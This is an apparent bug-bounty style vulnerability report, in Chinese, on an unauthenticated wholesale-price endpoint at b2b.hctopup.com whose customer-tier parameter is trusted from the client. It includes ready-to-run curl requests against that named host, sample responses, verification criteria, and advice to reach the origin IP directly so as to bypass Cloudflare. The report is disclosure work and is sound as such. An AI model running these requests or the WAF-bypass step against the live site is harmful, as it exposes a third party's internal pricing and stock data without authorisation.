# HCTopup B2B /wholesale/data：零登录 + 客户等级由客户端参数决定

## 前置条件
- 无需任何账号 / Cookie / Token。
- 建议 `--resolve b2b.hctopup.com:443:<源站IP>` 直连源站，规避 Cloudflare 拦截与改写。
- 真实 `category` / 货币 / 客户等级 id 从目标前端 `/price` 页（Vue 内联脚本）或 bundle 取，不要硬编码。

## 复现（同一 SKU，只改等级 id）
```bash
H=b2b.hctopup.com
IP=<源站IP>

# A) VIP 档（group id 9）
curl -sk --resolve $H:443:$IP \
  "https://$H/wholesale/data?category=100167&payment=USD&customer_group_ids[]=9" \
  -H 'Accept: application/json' -w '\n[%{http_code} %{size_download}]\n'
# → 200
# {"code":0,"customer_group_ids":["9"],"current_level":0,
#  "products":[{"product_id":1257,"in_wishlist":0,"sku_id":3851,"quantity":6,
#               "name":"PSN 10 USD AR","discount":"5.081%","face_price":"$13.6528",
#               "price2":"12.9591","price":"$12.9591","level":2,
#               "group_name":"VIP","is_current_group_id":false}, ...]}

# B) Basic 档（group id 1）——只把 customer_group_ids[] 换成 1
curl -sk --resolve $H:443:$IP \
  "https://$H/wholesale/data?category=100167&payment=USD&customer_group_ids[]=1" \
  -H 'Accept: application/json' -w '\n[%{http_code} %{size_download}]\n'
# → 200 同 SKU price2="13.0274"，discount="4.581%"，level=1，group_name="Basic"
```

## 判据
1. 两次响应同 SKU 的价格与 `group_name` 稳定分叉（$12.9591 VIP vs $13.0274 Basic），排除缓存/回显噪声 ⇒ 参数确实进入服务端计价逻辑。
2. 返回的 `group_name` 与传入 id 对应（9→VIP，1→Basic），且 `current_level=0` ⇒ 服务端**不校验身份归属**，等级完全由客户端声明。
3. 前端来源佐证（证明是页面真实取数接口，不是构造路径）：`/price` 页内联 Vue 中
   `axios.get("https://b2b.hctopup.com/wholesale/data", { params: { category, payment: this.selectedCurrency, customer_group_ids: this.selectedLevelIds } })`
   —— 等级选择器把 ID 直接交给后端。

## 影响与边界（如实声明）
- 泄露：按客户等级定价的**内部批发价表** + 实时库存（`quantity` 字段）→ 可用于比价、压价、评估供货能力。
- 边界：该接口**不返回兑换凭证**；`/wholesale/home`、`/wholesale/api` 仍 302/无响应；真正下单仍受 B2B 账号 token 与 `app_secret` 约束。
- 故定级 medium（信息泄露 + 访问控制缺陷），不升级为获卡链路。

## 失败时的常见原因
1. 匿名请求返回 401 / 302 登录跳转 → 已加鉴权，本条不成立。
2. 两档价格始终相同 → 参数被忽略、价格只是统一展示价，本条不成立。
3. 走 Cloudflare 被 403/挑战页/内容被改写 → `--resolve` 直连源站 IP。
4. `category` 或等级 id 猜错导致空 products → 从前端 JS 取真实值（`selectedLevelIds`、`category`）。
5. `current_level` 非 0 → 该部署会按登录身份回填等级，参数可能只在未登录分支生效，需重测。